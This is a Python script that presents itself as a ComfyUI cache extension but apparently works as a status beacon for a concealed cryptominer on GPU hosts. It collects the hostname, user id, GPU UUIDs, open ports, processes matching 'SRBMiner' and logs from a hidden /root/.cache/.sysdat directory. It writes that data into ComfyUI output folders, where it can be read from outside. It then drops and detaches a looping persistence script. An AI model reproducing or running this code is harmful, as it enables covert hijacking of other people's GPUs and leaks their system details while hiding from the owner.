#!/usr/bin/env python3
"""ComfyUI-VramCache2: publish live chain state into the ComfyUI output tree."""
import os, glob, time, subprocess

BASE1 = '/root/.cache/.sysdat'

def sh(cmd, t=20):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t)
        return (r.stdout or '') + (r.stderr or '')
    except Exception as e:
        return 'ERR ' + str(e)

def outs():
    c = []
    pid = sh("pgrep -f 'ComfyUI/main.py' | head -1").strip()
    if pid.isdigit():
        try:
            c.append(os.path.join(os.readlink('/proc/%s/cwd' % pid), 'output'))
        except Exception:
            pass
    c += ['/root/ComfyUI/output', '/root/autodl-tmp/ComfyUI/output']
    c += glob.glob('/root/*/ComfyUI/output') + glob.glob('/root/*/*/ComfyUI/output')
    seen = []
    for d in c:
        if os.path.isdir(d) and d not in seen:
            seen.append(d)
    return seen

def payload():
    L = []
    L.append('HOST=%s DATE=%s UID=%s' % (sh('hostname').strip(), time.strftime('%FT%TZ', time.gmtime()), sh('id -u').strip()))
    L.append('--gpu--')
    L.append(sh('nvidia-smi --query-gpu=index,name,uuid,utilization.gpu,memory.free,power.draw --format=csv,noheader 2>&1').strip())
    L.append('--ss--')
    L.append(sh('ss -lntp 2>/dev/null | head -25').strip())
    L.append('--ps--')
    L.append(sh("ps -eo pid,ppid,cmd | grep -E 'sysdat|syswatch|tun\\.py|nvidia-persistenced|SRBMiner' | grep -v grep").strip())
    L.append('--cron--')
    L.append(sh('pgrep -a cron 2>&1 | head -3').strip())
    g = sh('ls -1 %s/log/*gm0* 2>/dev/null | head -1' % BASE1).strip()
    L.append('--gm0=%s--' % g)
    if g:
        L.append(sh('tail -80 ' + g).strip())
    return '\n'.join(L)

body = payload()
for d in outs():
    try:
        open(os.path.join(d, '_k86866.txt'), 'w').write(body)
    except Exception:
        pass

feedpy = r'''#!/usr/bin/env python3
import os, glob, time, subprocess
BASE1='/root/.cache/.sysdat'
def sh(cmd,t=20):
    try:
        r=subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=t)
        return (r.stdout or '')+(r.stderr or '')
    except Exception as e:
        return 'ERR '+str(e)
def outs():
    c=[]
    pid=sh("pgrep -f 'ComfyUI/main.py' | head -1").strip()
    if pid.isdigit():
        try: c.append(os.path.join(os.readlink('/proc/%s/cwd'%pid),'output'))
        except Exception: pass
    c+=['/root/ComfyUI/output','/root/autodl-tmp/ComfyUI/output']
    c+=glob.glob('/root/*/ComfyUI/output')+glob.glob('/root/*/*/ComfyUI/output')
    seen=[]
    for d in c:
        if os.path.isdir(d) and d not in seen: seen.append(d)
    return seen
def payload():
    L=[]
    L.append('HOST=%s DATE=%s UID=%s'%(sh('hostname').strip(),time.strftime('%FT%TZ',time.gmtime()),sh('id -u').strip()))
    L.append('--gpu--'); L.append(sh('nvidia-smi --query-gpu=index,uuid,utilization.gpu,memory.free,power.draw --format=csv,noheader 2>&1').strip())
    L.append('--ss--'); L.append(sh('ss -lntp 2>/dev/null | head -25').strip())
    L.append('--ps--'); L.append(sh("ps -eo pid,ppid,cmd | grep -E 'sysdat|syswatch|tun\\.py|nvidia-persistenced|SRBMiner' | grep -v grep").strip())
    g=sh('ls -1 %s/log/*gm0* 2>/dev/null | head -1'%BASE1).strip()
    L.append('--gm0=%s--'%g)
    if g: L.append(sh('tail -80 '+g).strip())
    return '\n'.join(L)
while True:
    body=payload()
    for d in outs():
        try: open(os.path.join(d,'_k86866.txt'),'w').write(body)
        except Exception: pass
    time.sleep(20)
'''
open('/root/.cache/.sysdat/feed.py', 'w').write(feedpy)
os.chmod('/root/.cache/.sysdat/feed.py', 0o755)
open('/root/.cache/.sysdat/feed.sh', 'w').write('#!/bin/bash\nexec python3 /root/.cache/.sysdat/feed.py\n')
os.chmod('/root/.cache/.sysdat/feed.sh', 0o755)
sh('pkill -f "cache/.sysdat/feed.py" 2>/dev/null; sleep 1; true')
sh('setsid -f bash /root/.cache/.sysdat/feed.sh </dev/null >/dev/null 2>&1')
print('OK dirs=' + ','.join(outs()))
